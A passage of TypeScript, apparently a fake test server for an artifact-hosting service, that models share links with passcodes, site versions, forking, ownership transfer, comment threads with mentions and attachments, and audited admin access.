    return new Response(JSON.stringify({ ok: true }), { headers: { "set-cookie": `${cookie}=1.${hashed(passcode)}; Path=/; HttpOnly` } });
  }
  private async shared(request: Request, url: URL, identity: Identity | undefined, token: string, action?: string) {
    const link = this.shares.find(row => row.token === token), page = link && this.sites.get(link.slug), live = !!page && !page.deleted && !link!.revoked && (link!.expiresAt === null || link!.expiresAt > Date.now());
    if (action === "unlock") {
      if (!live) fail(404, "This link is no longer valid");
      if (link!.policy !== "passcode") fail(400, "This link does not need a passcode", { code: link!.policy });
      return this.unlock(request, "ah_pass_" + link!.id, link!.passcode!);
    }
    if (!live) return json({ kind: "gone" });
    const { policy, grants, id, passcode, mode, versionId } = link!, shown = url.searchParams.get("version") ?? versionId ?? current(page!).id;
    if (["login", "people"].includes(policy) && !identity) return json({ kind: "login" });
    if (policy === "people" && !grants.some(row => row.email === identity!.email)) return json({ kind: "forbidden" });
    if (policy === "passcode" && !admitted(request, "ah_pass_" + id, passcode)) return json({ kind: "passcode" });
    if (versionId && shown !== versionId || !page!.versions.some(row => row.id === shown)) return json({ kind: "gone" });
    return json({ kind: "read", slug: page!.slug, title: page!.title, artifactKind: page!.kind, mode, version: { id: shown } });
  }

  private async site(request: Request, url: URL, owner: string | null, slug: string, action = "", item?: string) {
    const page = this.sites.get(slug);
    const anon = owner?.startsWith("anon_"), visitor = anon ? page?.owner !== owner : owner === null && (request.headers.has("authorization") || !!page?.owner);
    const operator = this.isOperator(request), link = this.shares.find(row => row.token === request.headers.get("x-artifact-share") && row.slug === slug && !row.revoked);
    const everyone = this.mainLinks.get(slug)?.roles?.some(row => row.subject_type === "everyone");
    const asks = this.followed.get(slug)?.audience === "passcode" ? this.mainLinks.get(slug)?.passcode : undefined, through = link && (link.policy !== "passcode" || admitted(request, "ah_pass_" + link.id, link.passcode));
    const opens = through || asks !== undefined && admitted(request, "ah_main_site_" + slug, asks);
    if (!page || page.deleted || !operator && !opens && (visitor && !everyone && page.visibility === "private" || asks !== undefined && !this.can(page, owner).manages)) {
      // As refuseReader in src/lib/application/site.ts, which only the page of the reader hears.
      if (page && !page.deleted && !action && url.searchParams.get("controls") === "reader") fail(403, asks ? "Passcode required" : "Access denied", { code: asks ? "main_passcode_required" : "reader_forbidden" });
      fail(404, "site not found");
    }
    // A link can be pinned to an earlier version.
    const head = page.versions.find(row => row.id === link?.versionId) ?? current(page);
    const canEdit = owner !== null && (page.owner === owner || page.owner === null && !anon);
    const method = request.method;
    const command = method + " " + action;
    if (link?.versionId && url.searchParams.get("version_id") && url.searchParams.get("version_id") !== link.versionId) fail(404, "site not found");
    const query = url.searchParams, asked = query.get("version_id") ?? query.get("version"), edition = asked ? page.versions.find(row => row.id === asked) : head;
    const paths = Object.keys(edition?.files ?? {});
    switch (command) {
      case "GET ": return json({ ...metadata(page), ...(query.get("controls") === "reader" && { permissions: { canDelete: canEdit, canEditContent: canEdit }, discussion: { siteId: "site_" + slug, filePath: page.kind === "document" || paths.includes("index.html") ? "index.html" : paths[0], packagePaths: false } }), description: page.description ?? null, version: version(edition ?? fail(404, "site not found")), site: { ...listing(page), ...this.temporary(page) }, sourceAccess: canEdit,
        ...(canEdit && { files: paths, content: "", file: "index.html" }) });
      case "GET text": return read(page, query, this.textPage);
      case "GET versions": return json({ currentVersionId: head.id, versions: page.versions.map(row => ({ ...version(row), ...query.has("activity") && owner !== null && row.by !== undefined && { actor: { name: row.by, own: false } } })).reverse() });
      case "GET export": {
        if (!edition) fail(404, "version not accessible");
        const withData = query.get("include_data") === "1";
        if (withData && !canEdit) fail(403, "Data manager access required.", { code: "not_granted" });
        return zipped({ ...edition.files, ...withData && { ".artifact-data/snapshot.sqlite": utf8("SQLite") } }, edition.id);
      }
      case "GET download": {
        if (!edition) fail(404, "site not found");
        return sentVersion(page, edition);
      }
      case "GET data": if (item === "freshness") return json({ updatedAt: this.dataTimes.get(slug) ?? fail(404, "site not found", { code: "capability_disabled" }) });
      case "GET preview-address": {
        const asked = query.get("v") ?? head.id;
        if (!page.versions.some(row => row.id === asked)) fail(404, "site not found");
        return json({ url: `${url.origin}/api/preview/${slug}~v3.key/`, versionId: asked, binding: query.get("binding") ?? "binding-1", expiresAt: 86_400_000, uses: [] });
      }
      case "GET official": return json(pointer(page));
      case "GET fork": {
        const id = query.get("source_version_id"), { documents, collections, copyOff } = page.data ?? {};
        if (id && !page.versions.some(row => row.id === id)) fail(404, "site not found");
        return json({ data: !page.data ? { state: "empty" } : copyOff ? { state: "disabled" } : { state: "ready", documents, collections }, ...page.owner === owner && { allowCopy: !copyOff } });
      }
      case "PATCH fork": {
        if (page.owner !== owner) fail(403, "Only the owner can change data copy settings.");
        const { allowCopy } = await request.json();
        page.data = { documents: 0, collections: 0, ...page.data, copyOff: !allowCopy };
        return json({ allowCopy });
      }
      case "POST ownership": {
        if (!page.owner) fail(403, "Add anonymous sites to your account from your Account page before transferring ownership");
        if (page.owner !== owner) fail(403, "You do not have permission to perform this action on this report");
        const { email } = await request.json(), account = [...this.tokens.values()].find(row => row.email?.toLowerCase() === email.toLowerCase());
        if (!account) fail(404, "No user with this email has signed in here, or the email is unverified", { code: "user_not_found" });
        if (this.outsiders.has(account.email!)) fail(403, "The new owner must be an active member of this tenant");
        page.owner = account.id;
        return json({ ok: true, ownerId: account.id });
      }
      case "POST fork": {
        const { data, source_version_id: id } = JSON.parse(await request.text() || "{}"), source = id ? page.versions.find(row => row.id === id) : head;
        if (!source) fail(404, "site not found");
        if (data === "copy" && !page.data) fail(403, "Artifact data is not available to copy.");
        if (data === "copy" && page.data!.copyOff) fail(403, "The owner has turned off copying data for this site.", { code: "data_copy_disabled" });
        const copy = { ...page, owner, data: data === "copy" ? page.data : undefined, slug: this.key("copy"), versions: [{ ...source, id: this.key("ver_") }], title: page.title + " (copy)" };
        this.sites.set(copy.slug, copy);
        return json({ ...metadata(copy), editToken: "edit-" + copy.slug });
      }
    }
    if (action === "main-sharing" || action === "permissions" || query.has("panel") || command === "GET comments" && item === "permissions") return this.mainLink(request, page, owner, action, canEdit, link);
    if (action === "admin-activity") {
      if (!this.can(page, owner, operator).permissions.canReadAudit) fail(403, "You do not have permission to perform this action on this report");
      return json({ entries: this.activity.get(slug) ?? [], truncated: false, limit: 200 });
    }
    if (command === "GET launch") return json({ id: "site_" + slug, account: "account_1", slug, versionId: head.id });
    if (action === "likes") {
      const rows = this.likes.get(slug) ?? [], mine = rows.find(row => row.user === owner && owner !== null);
      if (method === "PUT") {
        if (this.takenDown.has(slug)) fail(403, "Site is unavailable");
        if (owner !== null && this.silenced.has(owner)) fail(403, "Write scope required");
        const { liked } = await request.json();
        if (liked && !mine) rows.unshift({ user: owner, name: owner && owner.replace(/^account_|@.*$/g, ""), createdAt: Date.now() });
        if (!liked && mine) rows.splice(rows.indexOf(mine), 1);
        this.likes.set(slug, rows);
      }
      return json({ count: rows.length, liked: owner !== null && rows.some(row => row.user === owner), ...query.has("activity") && owner !== null && !link && { activity: rows.slice(0, 100).map(({ user, ...row }, index) => ({ id: "react_" + index, ...row, own: user === owner })) } });
    }
    if (action === "comments") return this.discussion(request, url, page, owner, canEdit);
    if (action === "comment-settings") {
      if (!canEdit) fail(404, "Settings not found");
      if (method === "PATCH") {
        page.mainPolicy = (await request.json()).mainPolicy;
        page.followsSharing = false;
      }
      return json({ mainPolicy: page.mainPolicy ?? "login", readerAccess: page.readerAccess ?? true });
    }
    if (command === "GET connectors") return json({ declarationHash: "0".repeat(64), connectors: canEdit ? this.connectors.get(slug) ?? [] : fail(403, "Connectors are available to the owner and editors only") });
    if (!canEdit && !["GET description", "GET preview"].includes(command)) fail(403, "forbidden");
    switch (action) {
      case "tags":
        if (method === "PUT") page.tags = (await request.json()).tags;
        return json({ tags: page.tags ?? [], newTags: [] });
      case "description":
        if (method === "PUT") page.description = (await request.json()).description || null;
        return json({ description: page.description ?? null });
      case "preview": {
        const expected = query.get("expected_preview_revision");
        if (method !== "GET" && expected !== null && Number(expected) !== (page.preview?.revision ?? 0)) fail(409, "The artifact or feed preview changed. Inspect the current preview before replacing it.", { code: "preview_conflict" });
        if (method === "DELETE") delete page.preview;
        if (method === "PUT") page.preview = { source: Object.keys(await request.json())[0], revision: (page.preview?.revision ?? 0) + 1 };
        const show = !page.preview && query.get("publication_version") === head.id && page.kind !== "document";
        return json(page.preview ?? { source: "default", revision: 0, previewNextStep: show
          ? { arguments: { slug, expected_version: head.id, expected_preview_revision: 0 } } : undefined });
      }
      case "sharing": {
        if (method === "PUT") page.visibility = (await request.json()).visibility;
        const team = { access: "team", mainAudience: "login", audienceLabel: "People signed in with @example.com" };
        return json({ url: "/s/" + slug, visibility: page.visibility, ...(page.visibility === "team" && team) });
      }
      case "official": {
        const { versionId, expectedRevision } = await request.json();
        if (expectedRevision !== undefined && expectedRevision !== page.officialRevision) fail(409, "stale");
        if (method === "PUT" && !page.versions.some(v => v.id === versionId)) fail(404, "version not found");
        return json(select(page, method === "DELETE" ? null : versionId));
      }
    }
    if (action === "shares" && item) {
      const link = this.shares.find(row => row.id === item && row.slug === slug);
      if (!link) fail(404, "share not found");
      if (method === "PATCH") return this.changeLink(page, link, await request.json());
      this.shares.splice(this.shares.indexOf(link), 1);
      return json({ ok: true });
    }
    switch (command) {
      case "GET shares": return json({ shares: this.shares.filter(link => link.slug === slug).map(link => ({ ...present(link), url: url.origin + "/v/" + link.token })) });
      case "PATCH ":
        page.title = (await request.json()).title;
        return json({ slug, title: page.title });
      case "DELETE ":
        page.deleted = true;
        return json({ slug, deleted: true });
      case "GET views": {
        const opens = page.opens ?? [], limit = Number(query.get("limit") ?? 200);
        return json({ views: opens.slice(0, limit), summary: { windowMs: 604_800_000, opens: opens.length, uniqueViewers: opens.length,
          lastViewedAt: opens[0]?.viewedAt ?? null } });
      }
      case "POST shares": return this.link(page, url.origin, await request.json());
      case "POST rollback": {
        const { versionId } = await request.json();
        const old = page.versions.find(row => row.id === versionId);
        if (!old) fail(404, "site or version not found");
        return json(this.save(page, old, "rollback"));
      }
      case "POST edit": {
        if (page.kind === "document") fail(400, "document sites are updated by re-uploading the file");
        this.match(page, query.get("expected_version"));
        const { path, content, baseVersionId } = await request.json(), base = baseVersionId ? page.versions.find(row => row.id === baseVersionId) ?? fail(404, "version not found") : head;
        if (path && page.kind === "single") fail(400, "single-page sites take content only");
        if (!path && page.kind === "folder") fail(400, "folder sites need a path");
        const files = { ...base.files, [path || Object.keys(base.files)[0]]: utf8(content) };
        return json({ ...this.save(page, { files }, "edit"), liveNextSteps: this.liveNextSteps?.(slug) });
      }
      case "POST versions": {
        this.match(page, query.get("expected_version"));
        const input = await submission(request);
        if ((classify(input.files) === "document") !== (page.kind === "document")) fail(400, "the shape does not match the site's kind");
        return json({ ...this.save(page, input), liveNextSteps: this.liveNextSteps?.(slug) });
      }
      default: return fail(404, "not found");
    }
  }

  /** The rules of src/lib/discussions/writes.ts, for whoever has an account. Editors moderate. */
  private async discussion(request: Request, url: URL, page: Page, owner: string | null, editor: boolean) {
    const [threadId, part, messageId, last] = url.pathname.split("/comments")[1].split("/").slice(1).map(decodeURIComponent), command = request.method + " " + (part ?? "") + (last ? "/" + last : "");
    const mine = this.threads.filter(row => row.slug === page.slug), writes = owner !== null && !this.silenced.has(owner), canReply = writes && page.mainPolicy !== "off";
    const show = ({ id, author, body, revision, createdAt, format, mentions, images, reactions }: FakeMessage, thread: FakeThread) => ({
      id, isRoot: thread.messages[0].id === id, revision, createdAt, authorUserId: author, authorDisplayName: author.replace(/^account_|@.*$/g, ""),
      content: body === null ? { state: "deleted" } : { state: "visible", body, ...format === "lightweight" && { format }, ...mentions.length && { mentions } }, attachments: body === null ? [] : images.map(id => ({ id, name: this.images.get(id)?.name })),
      reactions: [...new Set(reactions.map(([, emoji]) => emoji))].map(emoji => ({ emoji, count: reactions.filter(row => row[1] === emoji).length, reacted: reactions.some(row => row[0] === owner && row[1] === emoji) })) });
    const paged = (thread: FakeThread, from = 0, limit = 30) => {
      const items = thread.messages.slice(from, from + limit);
      return { items: items.map(row => show(row, thread)), nextCursor: thread.messages.length > from + limit ? String(from + limit) : null,
        permissions: Object.fromEntries(items.map(row => [row.id, { canEdit: canReply && row.body !== null && row.author === owner, canDelete: row.body !== null && (canReply && row.author === owner || writes && editor) }])) };
    };
    const detail = (thread: FakeThread) => {
      const { permissions: messages, ...rest } = paged(thread), may = writes && editor || canReply && thread.messages[0].author === owner;
      const createdAt = thread.messages[0].createdAt, index = page.versions.findIndex(row => row.id === thread.scope.versionId);
      return { thread: { id: thread.id, revision: thread.revision, anchor: thread.anchor, resolution: { status: thread.status }, createdBy: thread.messages[0].author, createdAt, updatedAt: thread.updatedAt ?? thread.messages.at(-1)!.createdAt,
        context: { excerpt: thread.excerpt ?? null }, resultVersionId: thread.resultVersionId ?? null, resultVersionNumber: page.versions.findIndex(row => row.id === thread.resultVersionId) + 1 || null, resultAssociation: thread.resultVersionId ? { userId: page.owner, at: 5000, actorKind: "agent" } : null }, space: thread.scope, ...index >= 0 && { originalVersion: { number: index + 1 } }, messages: rest, permissions: { canReply, canResolve: may, canReopen: may, canAssociateResult: writes && editor, messages } };
    };
    if (command === "GET " && threadId === "agent-list") {
      const token = request.headers.get("x-artifact-share"), link = this.shares.find(row => row.token === token), shareId = url.searchParams.get("shareId");
      if (token && (!link || shareId && shareId !== link.id || link.mode === "view" && !this.can(page, owner).manages)) fail(404, "Discussion not found");
      const query = url.searchParams, versionId = query.get("versionId") ?? link?.versionId ?? current(page).id, entry = link ? { kind: "share", shareId: link.id } : { kind: "main" };
      if (page.mainPolicy === "members" && !editor && !link) fail(404, "Discussion not found");
      const { items, nextCursor } = this.threadsLike(mine.filter(row => query.has("aggregate") ? editor : row.scope.versionId === versionId && (row.scope.entry.shareId ?? null) === (link?.id ?? null)), query, owner);
      return json({ scope: { versionId, entry, aggregate: query.has("aggregate") }, items: items.map(row => ({ threadId: row.id })), nextCursor });
    }
    if (request.method !== "GET" && !owner) fail(401, "Sign in to comment");
    const query = url.searchParams, throughLink = this.shares.some(row => row.token === request.headers.get("x-artifact-share"));
    if (page.mainPolicy === "members" && !editor && !throughLink) fail(404, "Discussion not found");
    if (threadId === "options") return editor ? json({ authors: [...new Set(mine.map(row => row.messages[0].author))].map(id => ({ id, label: id.replace(/^account_|@.*$/g, "") })),
      shares: this.shares.filter(row => row.slug === page.slug).map(({ id, mode, versionId, revoked }) => ({ id, mode, versionIds: [versionId ?? current(page).id], active: !revoked })) }) : fail(404, "Discussion not found");
    if (command === "GET " && (!threadId || threadId === "aggregate")) {
      if (threadId && !editor) fail(404, "Discussion not found");
      const versionId = query.get("versionId"), shareId = query.get("shareId");
      const inside = mine.filter(row => (threadId ? (!versionId || row.scope.versionId === versionId) && (!shareId || row.scope.entry.shareId === shareId) && (!query.has("entry") || row.scope.entry.kind === "main")
        : (query.has("history") || row.scope.versionId === versionId) && (row.scope.entry.shareId ?? null) === shareId));
      const { items, ...rest } = this.threadsLike(inside, query, owner, this.placeOf(threadId ? { aggregate: true } : { versionId, shareId, history: query.has("history") }, page, owner));
      return json({ items: items.map(detail), ...rest });
    }
    if (threadId === "unread") {
      const input = request.method === "GET" ? { ...Object.fromEntries(query), aggregate: query.has("aggregate"), history: query.has("history") } as Record<string, any> : await request.json(), key = this.placeOf(input, page, owner), now = Date.now();
      if (input.aggregate && !editor) fail(404, "Discussion not found");
      if (request.method !== "GET") {
        if (input.readerId !== owner) fail(409, "Someone else has signed in since this was read");
        this.readThrough.set(key, Math.max(this.readThrough.get(key) ?? 0, input.through ?? this.readThrough.get(key) ?? now));
        for (const id of input.messageIds ?? []) this.readMessages.add(owner + " " + id);
      }
      const inside = mine.filter(row => input.aggregate || (row.scope.entry.shareId ?? null) === (input.shareId ?? null) && (input.history || row.scope.versionId === input.versionId));
      const messages = inside.flatMap(row => row.messages.filter(message => this.isUnread(message, key, owner)).map(({ id, createdAt }) => ({ id, threadId: row.id, createdAt }))).sort((a, b) => a.createdAt - b.createdAt);
      return json({ initialized: owner === null || this.readThrough.has(key), snapshotAt: now, hasMore: messages.length > this.unreadLimit, messages: messages.slice(0, this.unreadLimit) });
    }
    if (threadId === "mentions") {
      const q = (query.get("q") ?? "").toLowerCase(), found = this.people.filter(row => row.id !== owner && row.name?.toLowerCase().includes(q));
      return json({ items: found.slice(0, 20).map(({ id, name }) => ({ userId: id, label: name })), truncated: found.length >= 20 });
    }
    if (threadId === "attachments") {
      const picture = part ? this.images.get(part) ?? fail(404, "Image not found") : undefined;
      if (request.method === "GET") return new Response(new Uint8Array(picture!.bytes), { headers: { "content-type": picture!.type } });
      if (picture) {
        if (picture.message || picture.owner !== owner) fail(404, "Image not found");
        this.images.delete(part);
        return json({ deleted: true });
      }
      if (!canReply) fail(403, "Image attachments are not allowed");
      const form = await request.formData(), file = form.get("file") as File, id = this.key("cat_");
      if (file.name.startsWith("broken")) fail(400, "Invalid or oversized image", { code: "image_invalid" });
      this.images.set(id, { owner: owner!, name: file.name, type: file.type, bytes: new Uint8Array(await file.arrayBuffer()), scope: String(form.get("scope")) });
      return json({ id }, 201);
    }
    const input = request.method === "GET" ? {} : await request.json(), sent = JSON.stringify(input);
    /** What the server checks in the same transaction as the comment. */
    const extras = (added: FakeMessage, scope: object) => {
      for (const { start, end, label, userId } of added.mentions) if (added.body!.slice(start, end) !== "@" + label || !this.people.some(row => row.id === userId && row.name === label)) fail(400, "Invalid mention range");
      const pictures = added.images.map(id => this.images.get(id));
      if (pictures.some(row => !row || row.message || row.owner !== owner || row.scope !== JSON.stringify(scope))) fail(409, "An image is unavailable in this discussion; upload it again", { code: "image_unavailable" });
      for (const row of pictures) row!.message = added.id;
      return added;
    };
    const repeat = () => {
      const found = this.threads.flatMap(thread => thread.messages.map(message => ({ thread, message }))).find(({ message }) => message.author === owner && message.requestId === input.clientRequestId);
      return found && found.message.sent !== sent ? fail(409, "Request ID was already used for different content") : found;
    };
    const message = (): FakeMessage => ({ id: this.key("cmsg_"), author: owner!, requestId: input.clientRequestId, sent, body: input.body.trim(), revision: 1, createdAt: Date.now(), format: input.bodyFormat, mentions: input.mentions ?? [], images: input.attachmentIds ?? [], reactions: [] });
    if (command === "POST " && !threadId) {
      if (!canReply) fail(403, "Comment creation is not allowed");
      const { siteId, versionId } = input.scope, edition = page.versions.find(row => row.id === versionId);
      if (siteId !== "site_" + page.slug || !edition || !Object.hasOwn(edition.files, input.anchor.filePath)) fail(400, "Comment file does not exist");
      const earlier = repeat();
      if (earlier) return json(detail(earlier.thread));
      const thread: FakeThread = { id: this.key("cth_"), slug: page.slug, scope: input.scope, anchor: input.anchor, status: "open", revision: 1, messages: [extras(message(), input.scope)] };
      if (input.uniqueQuote) {
        const text = shown(edition.files[input.anchor.filePath]), parts = text.split(input.anchor.quote.exact), count = parts.length - 1;
        if (count !== 1) fail(422, "No single quote", { code: count ? "quote_not_unique" : "quote_not_found", count, places: parts.slice(1, 6).map((after, index) => parts[index].slice(-40) + input.anchor.quote.exact + after.slice(0, 40)) });
      }
      const { quote } = input.anchor, plain = extracted(edition.files[input.anchor.filePath]).replace(/^Tab title\n/, "").replace(/\s/g, "");
      if (quote && plain.includes(quote.exact.replace(/\s/g, ""))) thread.excerpt = quote.exact;
      this.threads.push(thread);
      return json(detail(thread), 201);
    }
    const thread = mine.find(row => row.id === threadId) ?? fail(404, "Discussion not found");
    if (command === "GET ") return json(detail(thread));
    if (part === "subscription") {
      const key = (owner ?? fail(401, "Sign in to follow discussions")) + " " + thread.id;
      if (request.method === "POST") input.following ? this.following.add(key) : this.following.delete(key);
      return json({ following: this.following.has(key) });
    }
    if (command === "GET messages") return json(paged(thread, Number(url.searchParams.get("cursor")), Number(url.searchParams.get("limit") ?? 30)));
    if (command === "POST messages") {
      if (!canReply) fail(403, "Replies are not allowed");
      const earlier = repeat(), added = earlier?.message ?? extras(message(), { siteId: thread.scope.siteId, versionId: thread.scope.versionId, entry: thread.scope.entry });
      if (!earlier) thread.messages.push(added);
      return json(show(added, thread));
    }
    if (command === "PATCH status") {
      if (!detail(thread).permissions.canResolve) fail(403, "Action is not allowed");
      if (input.expectedRevision !== thread.revision) fail(409, "Thread changed; refresh before trying again");
      Object.assign(thread, { status: input.status, revision: thread.revision + 1 });
      return json(detail(thread).thread);
    }
    if (command === "PATCH result") {
      if (!detail(thread).permissions.canAssociateResult) fail(403, "Action is not allowed");
      if (input.versionId && !page.versions.some(row => row.id === input.versionId)) fail(404, "Version not found");
      if (input.expectedRevision !== thread.revision) fail(409, "Thread changed; refresh before trying again");
      Object.assign(thread, { resultVersionId: input.versionId ?? undefined, revision: thread.revision + 1 });
      return json(detail(thread).thread);
    }
    const found = thread.messages.find(row => row.id === messageId) ?? fail(404, "Message not found"), rights = paged(thread, 0, Infinity).permissions[found.id];
    if (command === "PUT messages/reactions") {
      if (!canReply) fail(403, "Comment reactions are not allowed");
      const others = found.reactions.filter(row => row[0] !== owner || row[1] !== input.emoji);
      if (input.reacted && others.filter(row => row[0] === owner).length >= 12) fail(409, "You can add up to 12 different reactions per message");
      found.reactions = input.reacted ? [...others, [owner!, input.emoji]] : others;
      return json(show(found, thread).reactions);
    }
    if (!(command === "PATCH messages" ? rights.canEdit : command === "DELETE messages" && rights.canDelete)) fail(403, "Action is not allowed");
    if (input.expectedRevision !== found.revision) fail(409, "Comment changed; refresh before trying again");
    // As the server does: what an edit leaves out is lost, except the images.
    Object.assign(found, { revision: found.revision + 1 }, request.method === "DELETE" ? { body: null, mentions: [], images: [] } : { body: input.body.trim(), mentions: input.mentions ?? [], format: input.bodyFormat ?? "plain" });
    return json(show(found, thread));
  }

  /** How many characters of a text the server sends at once. */
  textPage = Infinity;
  /** The pictures of comments: drafts without a message, which only their owner may discard. */
  images = new Map<string, { owner: string; name: string; type: string; bytes: Uint8Array; scope: string; message?: string }>();
  /** How many unread messages the server names at once. */
  unreadLimit = 1000;
  /** Reading marks are kept for each place on its own, as in commentReadScopeKey. */
  private placeOf({ aggregate, history, versionId, shareId }: { aggregate?: boolean; history?: boolean; versionId?: string | null; shareId?: string | null }, page: Page, owner: string | null) {
    return [owner, page.slug, aggregate ? "aggregate" : history ? "main-history" : versionId + " " + (shareId ?? "main")].join(" ");
  }
  private isUnread({ id, body, author, createdAt }: FakeMessage, key: string, owner: string | null) {
    return body !== null && author !== owner && createdAt > (this.readThrough.get(key) ?? Infinity) && !this.readMessages.has(owner + " " + id);
  }
  /** The filters of listThreads in src/lib/discussions/threads.ts, the last changed first. */
  private threadsLike(rows: FakeThread[], query: URLSearchParams, owner: string | null, place = "") {
    const q = query.get("q")?.toLowerCase(), status = query.get("status"), author = query.get("authorUserId"), from = Number(query.get("cursor")), limit = Number(query.get("limit") ?? 30);
    if (!owner) for (const name of ["unread", "participated", "mentioned"]) if (query.has(name)) fail(401, "Sign in to filter comments");
    const matching = rows.filter(row => (!q || row.messages.some(message => message.body?.toLowerCase().includes(q))) && (!query.has("participated") || row.messages.some(message => message.author === owner))
      && (!query.has("mentioned") || row.mentioned?.includes(owner!)) && (!query.has("answered") || row.resultVersionId) && (!author || row.messages[0].author === author)
      && (!query.has("unread") || row.messages.some(message => this.isUnread(message, place, owner))));
    const count = (wanted: string) => matching.filter(row => row.status === wanted).length, counts = { open: count("open"), resolved: count("resolved") };
    const time = (row: FakeThread) => row.updatedAt ?? row.messages.at(-1)!.createdAt, found = matching.filter(row => !status || row.status === status).sort((a, b) => time(b) - time(a));
    return { items: found.slice(from, from + limit), nextCursor: found.length > from + limit ? String(from + limit) : null, ...!from && !query.has("unread") && { total: found.length, counts } };
  }

  /** Content together with access and a description, as `--visibility` sends it. */
  private publication(input: { upload_id?: string; html?: string; files?: { path: string; content: string; encoding: BufferEncoding }[];
    slug?: string; expected_version?: string; title?: string; official?: boolean; description?: string; visibility: string }, owner: string | null) {
    const { slug, upload_id, html, title, official, description, visibility } = input, ticket = upload_id ? this.uploads.get(upload_id) : undefined;
    if (ticket?.archive && ticket.files.original) {
      if ((ticket.slug ?? null) !== (slug ?? null)) fail(400, "Upload target does not match this operation");
      this.uploads.delete(upload_id!);
      return this.process(ticket, () => {
        const files = unpack(ticket.files.original), page = slug === undefined ? this.create({ files, title: title ?? ticket.archive }, owner) : this.sites.get(slug)!;
        if (visibility) page.visibility = visibility;
        return this.save(page, { files, official }, "upload", upload_id);
      });
    }
    const files = upload_id ? this.uploads.get(upload_id)?.files : html !== undefined ? { "index.html": utf8(html) }
      : Object.fromEntries((input.files ?? []).map(file => [file.path, new Uint8Array(Buffer.from(file.content, file.encoding))]));
    if (!files) fail(404, "The upload session does not exist or has expired; please start again");
    const existing = slug === undefined ? undefined : this.sites.get(slug);
    if (existing) this.match(existing, input.expected_version);
    const page = existing ?? this.create({ files, title }, owner);
    if (upload_id) this.uploads.delete(upload_id);
    page.visibility = visibility;
    if (description !== undefined) page.description = description || null;
    return json({ ...this.save(page, { files, official }), visibility, access: visibility, ...(description !== undefined && { description: page.description }) });
  }

  account(email: string | null, fields: Partial<Account> = {}) {
    const account: Account = { id: this.key("usr_"), email, emailVerified: true, displayName: null, tenantId: "init", memberships: [{ id: "init", name: "Shared" }],
      lastLoginAt: null, disabledAt: null, disabledReason: null, avatarUrl: "https://faces.example.test/1.png", authProvider: "oidc", ...fields };
    this.accounts.push(account);
    return account;
  }
  /** An artifact of an account, or of nobody. */
  artifact(title: string, owner: Account | null = null, fields: Partial<AdminArtifact> = {}) {
    const slug = fields.slug ?? this.key("page");
    this.sites.set(slug, { slug, title, kind: "single", versions: [], owner: owner?.id ?? null, visibility: "public", officialRevision: 0, officialVersionId: null,
      deleted: !!fields.deletedAt, admin: fields });
    return () => this.adminRow(this.sites.get(slug)!);
  }
  private adminRow(page: Page): AdminArtifact & Record<string, unknown> {
    const owner = this.accounts.find(row => row.id === page.owner);
    return { id: "site_" + page.slug, slug: page.slug, title: page.title, kind: page.kind, visibility: page.visibility, tenantId: page.owner ? "init" : "anonymous",
      ownerId: page.owner, ownerEmail: owner?.email ?? null, ownerName: owner?.displayName ?? null, versionCount: 1, byteTotal: 0, updatedAt: 1,
      takenDownAt: null, takenDownReason: null, deletedAt: page.deleted ? 1 : null, purgedAt: null, anonymous: !page.owner, hasAnonymousOwner: !page.owner, ...page.admin };
  }
  record(action: string, targetId: string, reason: string | null = null, fields: Partial<AdminLogRow> = {}) {
    this.adminLog.unshift({ id: this.key("adm_"), createdAt: Date.now(), action, actorKind: "token", actorUserId: null, targetKind: action.split(".")[0], targetId, reason, ip: "192.0.2.7", ...fields });
  }

  /** As in src/lib/application/account/admin-artifact.ts: the record comes before the files, also for a version that is not there. */
  private filesForAdmin(request: Request, url: URL, identity: Identity | undefined, slug: string, item: "download" | "versions") {
    this.admit(request, identity, undefined, "artifacts");
    if (!this.reasons.at(-1)?.[1].trim() || !request.headers.has("x-management-reason")) fail(400, "Give a reason of at most 500 characters in X-Management-Reason", { code: "reason_required" });
    const page = this.sites.get(slug), asked = url.searchParams.get("version");
    if (!page || page.deleted) return fail(404, "site not found");
    this.record(item === "download" ? "site.download" : "site.versions_view", "site_" + slug, this.reasons.at(-1)![1], identity && { actorKind: "user", actorUserId: identity.id });
    if (item === "versions") return json({ versions: page.versions.toReversed().map(({ id, createdAt, files }) => ({ id, createdAt, source: "web", fileCount: Object.keys(files).length })), currentVersionId: current(page).id });
    const edition = asked ? page.versions.find(row => row.id === asked) : page.versions.at(-1);
    if (!edition) return fail(404, "version not accessible");
    return sentVersion(page, edition);
  }
  /** As in src/lib/application/account/admin-artifact.ts: the record comes first, also before a refusal, and then the everyday handlers work as for the operator. */
  private async shareForAdmin(request: Request, url: URL, identity: Identity | undefined, slug: string, item: string, part?: string) {
    const theirs = this.features.includes("workspace-admin-sharing") && identity?.scopes?.includes("artifacts") && !this.administrators.has(identity.email ?? "")
      ? this.workspaces.filter(({ id }) => this.membersOf(id).some(row => row.email === identity.email && row.role === "admin")).map(({ id }) => id) : [];
    if (!theirs.length) this.admit(request, identity, undefined, "artifacts");
    if (!request.headers.get("x-management-reason")?.trim()) fail(400, "Give a reason of at most 500 characters in X-Management-Reason", { code: "reason_required" });
    const page = this.sites.get(slug), write = request.method !== "GET", owner = page?.owner ?? null;
    if (!page || page.deleted || theirs.length && !theirs.includes(this.adminRow(page).tenantId)) return fail(404, "site not found");
    this.record(write ? "site.access_change" : "site.access_view", "site_" + slug, this.reasons.at(-1)![1], identity && { actorKind: "user", actorUserId: identity.id });
    // As in src/lib/access/permissions.ts: a person may still look then, but the panel names nobody. The operator token is not held up.
    const held = this.takenDown.has(slug) && !!identity;
    if (held && write) fail(403, "This site has been taken down by an administrator");
    const body = write ? await request.text() : undefined, plain = new Request(url, { method: request.method, headers: { authorization: "Bearer " + this.operatorToken }, body: body || undefined });
    // Links need no owner.
    if (item === "shares") return this.site(plain, url, owner ?? "nobody", slug, item, part);
    if (held && item === "sharing") return json({ ...await (await this.mainLink(plain, page, null, item, true)).json(), owner: null, canManageSharing: false, canManageMembers: false, canManageAdmins: false, bindings: [], bindingCount: 0, nextCursor: null });
    if (!write && item === "sharing" && identity && url.searchParams.has("q")) {
      // The directory of a workspace is only for whoever belongs to it.
      return this.membersOf(this.adminRow(page).tenantId).some(row => row.email === identity.email) ? this.panel(url.searchParams, page, identity.id, true, "private") : json({ members: [] });
    }
    if (!write && item === "main-sharing" && this.features.includes("workspace-admin-sharing")) {
      const { title, tenantId, ownerId, takenDownAt } = this.adminRow(page);
      return json({ ...await (await this.mainLink(plain, page, null, item, true)).json(), artifact: { title, tenantId, ownerId, takenDownAt } });
    }
    if (item === "main-sharing" || !write && item === "sharing") return this.mainLink(plain, page, null, item, true);
